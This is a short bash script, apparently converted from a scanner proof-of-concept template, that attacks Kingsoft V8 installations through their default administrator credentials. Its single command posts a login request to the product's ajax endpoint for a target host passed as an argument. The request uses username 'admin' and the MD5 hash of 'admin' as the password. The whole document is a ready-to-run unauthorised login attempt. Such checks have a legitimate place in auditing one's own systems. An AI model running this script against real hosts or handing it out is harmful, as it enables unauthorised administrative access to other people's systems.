#!/bin/bash
# Converted from pocs\kingsoft-v8-default-password.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/inter/ajax.php?cmd=get_user_login_cmd" "{\"get_user_login_cmd\":{\"name\":\"admin\",\"password\":\"21232f297a57a5a743894a0e4a801fc3\"}}"
